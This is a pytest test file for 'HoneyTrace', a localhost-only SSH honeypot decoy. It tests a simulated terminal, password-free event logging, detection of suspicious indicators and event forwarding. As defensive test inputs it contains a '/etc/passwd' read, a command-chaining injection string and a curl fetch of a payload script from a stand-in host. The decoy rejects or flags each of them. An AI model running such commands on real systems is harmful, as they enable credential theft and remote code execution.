"""Automated tests for the HoneyTrace low-interaction SSH decoy."""

import asyncio
import json
from pathlib import Path
import sys
import time
import uuid

import asyncssh
import httpx
import pytest

PROJECT_ROOT = Path(__file__).resolve().parent.parent
if str(PROJECT_ROOT) not in sys.path:
    sys.path.insert(0, str(PROJECT_ROOT))

from app.forwarder import HoneyTraceForwarder, build_ssh_canonical_payload, normalize_severity  # noqa: E402
from app.logger import JSONLEventLogger, SSHEvent  # noqa: E402
from app.ssh_server import start_ssh_decoy_server  # noqa: E402
from app.terminal import SimulatedTerminal  # noqa: E402


def _read_events(log_file: Path) -> list[dict]:
    """Parse all JSON lines written to the test events.jsonl file."""
    content = log_file.read_text(encoding="utf-8").strip()
    if not content:
        return []
    return [json.loads(line) for line in content.splitlines() if line.strip()]


def test_terminal_simulates_only_allowed_commands() -> None:
    """Only the 7 harmless commands are accepted; all others are rejected safely."""
    term = SimulatedTerminal(username="analyst")

    assert term.execute("whoami").output == "analyst"
    assert term.execute("pwd").output == "/home/analyst"
    assert "notes.txt" in term.execute("ls").output
    assert "ubuntu-sim-01" in term.execute("uname").output
    assert "uid=1001(analyst)" in term.execute("id").output
    assert "Available commands" in term.execute("help").output

    exit_res = term.execute("exit")
    assert exit_res.should_exit is True

    disallowed = term.execute("cat /etc/passwd")
    assert disallowed.is_allowed is False
    assert "command not found" in disallowed.output

    injection = term.execute("ls; whoami")
    assert injection.is_allowed is False
    assert "command not found" in injection.output


def test_auth_metadata_and_password_exclusion(tmp_path: Path) -> None:
    """SSH auth attempts log metadata and severity, never attempted passwords."""

    async def scenario() -> None:
        log_file = tmp_path / "events.jsonl"
        server, _ = await start_ssh_decoy_server(
            host="127.0.0.1",
            port=0,
            events_path=log_file,
            decoy_credentials={"analyst": "RightDecoyPass1!"},
        )
        port = server.get_port()

        wrong_secret = "WrongSecretPassword999!"
        right_secret = "RightDecoyPass1!"

        try:
            # 1. Failed authentication attempt
            with pytest.raises(asyncssh.PermissionDenied):
                async with asyncssh.connect(
                    "127.0.0.1",
                    port=port,
                    username="root",
                    password=wrong_secret,
                    known_hosts=None,
                ):
                    pass

            # 2. Successful authentication attempt
            async with asyncssh.connect(
                "127.0.0.1",
                port=port,
                username="analyst",
                password=right_secret,
                known_hosts=None,
            ) as conn:
                result = await conn.run("whoami")
                assert result.stdout.strip() == "analyst"

            await asyncio.sleep(0.05)
        finally:
            server.close()
            await server.wait_closed()

        raw_log = log_file.read_text(encoding="utf-8")
        assert wrong_secret not in raw_log
        assert right_secret not in raw_log

        events = _read_events(log_file)
        auth_events = [e for e in events if e["event_type"] == "ssh_auth_attempt"]
        assert len(auth_events) == 2

        failed_evt, success_evt = auth_events
        assert failed_evt["username"] == "root"
        assert failed_evt["auth_outcome"] == "failure"
        assert failed_evt["source_ip"] == "127.0.0.1"
        assert failed_evt["timestamp_utc"].endswith("+00:00")
        assert str(uuid.UUID(failed_evt["session_id"])) == failed_evt["session_id"]

        assert success_evt["username"] == "analyst"
        assert success_evt["auth_outcome"] == "success"

    asyncio.run(scenario())


def test_interactive_shell_commands_over_ssh(tmp_path: Path) -> None:
    """Interactive SSH session handles supported commands and exit cleanly."""

    async def scenario() -> None:
        log_file = tmp_path / "events.jsonl"
        server, _ = await start_ssh_decoy_server(
            host="127.0.0.1",
            port=0,
            events_path=log_file,
            decoy_credentials={"analyst": "honeytrace-demo"},
        )
        port = server.get_port()

        try:
            async with asyncssh.connect(
                "127.0.0.1",
                port=port,
                username="analyst",
                password="honeytrace-demo",
                known_hosts=None,
            ) as conn:
                async with conn.create_process() as proc:
                    proc.stdin.write("pwd\nls\nuname\nid\nhelp\nexit\n")
                    await proc.stdin.drain()
                    stdout_data, _ = await proc.communicate()

            await asyncio.sleep(0.05)
        finally:
            server.close()
            await server.wait_closed()

        assert "/home/analyst" in stdout_data
        assert "notes.txt  reports  status.log" in stdout_data
        assert "ubuntu-sim-01" in stdout_data
        assert "uid=1001(analyst)" in stdout_data
        assert "Available commands" in stdout_data
        assert "logout" in stdout_data

    asyncio.run(scenario())


def test_suspicious_indicators_detection(tmp_path: Path) -> None:
    """Detector flags repeated failures, multiple usernames, unusual commands, and repeated connections."""

    async def scenario() -> None:
        log_file = tmp_path / "events.jsonl"
        server, _ = await start_ssh_decoy_server(
            host="127.0.0.1",
            port=0,
            events_path=log_file,
            decoy_credentials={"analyst": "honeytrace-demo"},
            connection_threshold=3,
            auth_failure_threshold=2,
            username_threshold=3,
        )
        port = server.get_port()

        try:
            # Connection 1: failed auth as 'root'
            with pytest.raises(asyncssh.PermissionDenied):
                async with asyncssh.connect(
                    "127.0.0.1",
                    port=port,
                    username="root",
                    password="bad1",
                    known_hosts=None,
                ):
                    pass

            # Connection 2: failed auth as 'admin' (triggers repeated_auth_failures)
            with pytest.raises(asyncssh.PermissionDenied):
                async with asyncssh.connect(
                    "127.0.0.1",
                    port=port,
                    username="admin",
                    password="bad2",
                    known_hosts=None,
                ):
                    pass

            # Connection 3: auth as 'analyst' (3rd connection + 3rd username) + unusual command
            async with asyncssh.connect(
                "127.0.0.1",
                port=port,
                username="analyst",
                password="honeytrace-demo",
                known_hosts=None,
            ) as conn:
                res = await conn.run("curl http://example.invalid/payload.sh")
                assert "command not found" in res.stdout

            await asyncio.sleep(0.05)
        finally:
            server.close()
            await server.wait_closed()

        events = _read_events(log_file)
        all_rules = {
            ind["rule"]
            for event in events
            for ind in event.get("threat_indicators", [])
        }
        assert "repeated_connections" in all_rules
        assert "repeated_auth_failures" in all_rules
        assert "multiple_usernames_attempted" in all_rules
        assert "unusual_command_attempt" in all_rules

    asyncio.run(scenario())


def test_non_localhost_binding_is_rejected(tmp_path: Path) -> None:
    """Security policy rejects binding to non-localhost interfaces."""

    async def scenario() -> None:
        with pytest.raises(ValueError, match="127.0.0.1"):
            await start_ssh_decoy_server(
                host="0.0.0.0",
                port=2222,
                events_path=tmp_path / "events.jsonl",
            )

    asyncio.run(scenario())


def test_logger_handles_io_errors_safely(tmp_path: Path) -> None:
    """Logging to an invalid path returns False without crashing."""
    bad_path = tmp_path / "dir_not_file"
    bad_path.mkdir()

    event_logger = JSONLEventLogger(log_path=bad_path)
    evt = SSHEvent(
        event_id=str(uuid.uuid4()),
        session_id=str(uuid.uuid4()),
        event_type="ssh_connection",
        timestamp_utc="2026-12-12T11:00:00+00:00",
        source_ip="127.0.0.1",
    )
    assert event_logger.log_event(evt) is False


def test_ssh_canonical_payload_and_severity_normalization() -> None:
    """SSH 'info' severity maps to 'low' and command/auth details are preserved safely."""
    assert normalize_severity("info") == "low"
    assert normalize_severity("high") == "high"

    evt = SSHEvent(
        event_id="33333333-3333-4333-8333-333333333333",
        session_id="44444444-4444-4444-8444-444444444444",
        event_type="ssh_command",
        timestamp_utc="2026-12-12T11:30:00+00:00",
        source_ip="198.51.100.4",
        username="analyst",
        auth_outcome="success",
        command="cat /etc/passwd",
        severity="info",
        threat_indicators=[],
        details={"password": "should_never_forward"},
    )
    payload = build_ssh_canonical_payload(evt, simulation_id="sim-ssh-1")

    assert payload["honeypot_id"] == "ssh-decoy"
    assert payload["event_type"] == "ssh_command"
    assert payload["session_id"] == "44444444-4444-4444-8444-444444444444"
    assert payload["severity"] == "low"
    assert payload["details"]["protocol"] == "ssh"
    assert payload["details"]["sensor_event_id"] == "33333333-3333-4333-8333-333333333333"
    assert payload["details"]["simulation_id"] == "sim-ssh-1"
    assert payload["details"]["username"] == "analyst"
    assert payload["details"]["auth_outcome"] == "success"
    assert payload["details"]["command"] == "cat /etc/passwd"
    assert "password" not in payload["details"]


def test_ssh_forwarding_success_unavailable_and_password_exclusion(tmp_path: Path) -> None:
    """SSH decoy forwards canonical events without passwords and queues failures."""
    forwarded: list[dict] = []

    def ok_handler(request: httpx.Request) -> httpx.Response:
        forwarded.append(json.loads(request.content.decode("utf-8")))
        return httpx.Response(201, json={"status": "created"})

    ok_client = httpx.Client(transport=httpx.MockTransport(ok_handler))
    ok_forwarder = HoneyTraceForwarder(
        enabled=True,
        backoff_seconds=0.0,
        pending_path=tmp_path / "pending.jsonl",
        http_client=ok_client,
    )

    secret_pw = "SSHSecretPass999!"

    async def run_ok() -> None:
        server, _ = await start_ssh_decoy_server(
            host="127.0.0.1",
            port=0,
            events_path=tmp_path / "events.jsonl",
            decoy_credentials={"analyst": secret_pw},
            forwarder=ok_forwarder,
            simulation_id="sim-ssh-42",
        )
        try:
            async with asyncssh.connect(
                "127.0.0.1",
                port=server.get_port(),
                username="analyst",
                password=secret_pw,
                known_hosts=None,
            ) as conn:
                await conn.run("whoami")
            await asyncio.sleep(0.05)
        finally:
            server.close()
            await server.wait_closed()

    asyncio.run(run_ok())
    assert ok_forwarder.flush(timeout=3.0)
    ok_forwarder.close()
    ok_client.close()

    assert len(forwarded) >= 3
    assert all(secret_pw not in json.dumps(item) for item in forwarded)
    assert all(item["details"]["simulation_id"] == "sim-ssh-42" for item in forwarded)
    assert all(item["severity"] in {"low", "medium", "high", "critical"} for item in forwarded)

    # HoneyTrace unavailable + retry recovery
    pending_file = tmp_path / "pending_ssh.jsonl"
    attempts = 0

    def down_then_ok(request: httpx.Request) -> httpx.Response:
        nonlocal attempts
        attempts += 1
        if attempts <= 2:
            raise httpx.ConnectError("Connection refused", request=request)
        return httpx.Response(201, json={"status": "ok"})

    retry_client = httpx.Client(transport=httpx.MockTransport(down_then_ok))
    retry_forwarder = HoneyTraceForwarder(
        enabled=True,
        max_retries=1,
        backoff_seconds=0.0,
        pending_path=pending_file,
        http_client=retry_client,
    )
    sample = build_ssh_canonical_payload(SSHEvent(
        event_id=str(uuid.uuid4()),
        session_id=str(uuid.uuid4()),
        event_type="ssh_connection",
        timestamp_utc="2026-12-12T11:31:00+00:00",
        source_ip="127.0.0.1",
        severity="info",
    ))
    assert retry_forwarder.forward_payload(sample) is False
    assert pending_file.exists()
    assert retry_forwarder.flush_pending() == 1
    assert not pending_file.exists()
    retry_forwarder.close()
    retry_client.close()


def test_ssh_server_shutdown_closes_forwarder_and_preserves_undelivered(
    tmp_path: Path,
) -> None:
    """Server shutdown closes the forwarder, stops accepting, and persists undelivered events."""
    pending_file = tmp_path / "pending_shutdown.jsonl"

    def slow_fail_handler(request: httpx.Request) -> httpx.Response:
        raise httpx.ConnectError("HoneyTrace offline", request=request)

    offline_client = httpx.Client(transport=httpx.MockTransport(slow_fail_handler))
    forwarder = HoneyTraceForwarder(
        enabled=True,
        max_retries=0,
        backoff_seconds=0.0,
        retry_interval_seconds=10.0,
        pending_path=pending_file,
        http_client=offline_client,
    )

    async def scenario() -> None:
        server, _ = await start_ssh_decoy_server(
            host="127.0.0.1",
            port=0,
            events_path=tmp_path / "events.jsonl",
            decoy_credentials={"analyst": "honeytrace-demo"},
            forwarder=forwarder,
        )
        try:
            async with asyncssh.connect(
                "127.0.0.1",
                port=server.get_port(),
                username="analyst",
                password="honeytrace-demo",
                known_hosts=None,
            ) as conn:
                await conn.run("whoami")
            await asyncio.sleep(0.05)
        finally:
            server.close()
            await server.wait_closed()

    asyncio.run(scenario())

    assert forwarder.is_closed is True
    assert forwarder.is_accepting is False
    assert pending_file.exists()
    pending_before_late = _read_events(pending_file)
    assert len(pending_before_late) >= 3

    # Late event submitted after shutdown is still preserved in pending_events.jsonl
    late_payload = build_ssh_canonical_payload(
        SSHEvent(
            event_id=str(uuid.uuid4()),
            session_id=str(uuid.uuid4()),
            event_type="ssh_disconnect",
            timestamp_utc="2026-12-12T11:32:00+00:00",
            source_ip="127.0.0.1",
            severity="info",
        )
    )
    forwarder.enqueue(late_payload)
    pending_after_late = _read_events(pending_file)
    assert len(pending_after_late) == len(pending_before_late) + 1
    offline_client.close()


def test_ssh_periodic_pending_recovery_without_new_events(tmp_path: Path) -> None:
    """Worker retries pending_events.jsonl periodically even with no new incoming events."""
    pending_file = tmp_path / "pending_periodic.jsonl"
    sample = build_ssh_canonical_payload(
        SSHEvent(
            event_id=str(uuid.uuid4()),
            session_id=str(uuid.uuid4()),
            event_type="ssh_connection",
            timestamp_utc="2026-12-12T11:33:00+00:00",
            source_ip="127.0.0.1",
            severity="info",
        )
    )
    pending_file.write_text(json.dumps(sample) + "\n", encoding="utf-8")

    attempts = 0
    delivered: list[dict] = []

    def recover_on_second(request: httpx.Request) -> httpx.Response:
        nonlocal attempts
        attempts += 1
        if attempts == 1:
            raise httpx.ConnectError("Still starting", request=request)
        delivered.append(json.loads(request.content.decode("utf-8")))
        return httpx.Response(201, json={"status": "created"})

    client = httpx.Client(transport=httpx.MockTransport(recover_on_second))
    forwarder = HoneyTraceForwarder(
        enabled=True,
        max_retries=0,
        backoff_seconds=0.0,
        retry_interval_seconds=0.05,
        pending_path=pending_file,
        http_client=client,
    )
    try:
        deadline = time.monotonic() + 2.0
        while pending_file.exists() and time.monotonic() < deadline:
            time.sleep(0.03)
        assert not pending_file.exists()
        assert len(delivered) == 1
        assert delivered[0]["details"]["sensor_event_id"] == sample["details"]["sensor_event_id"]
    finally:
        forwarder.close()
        client.close()
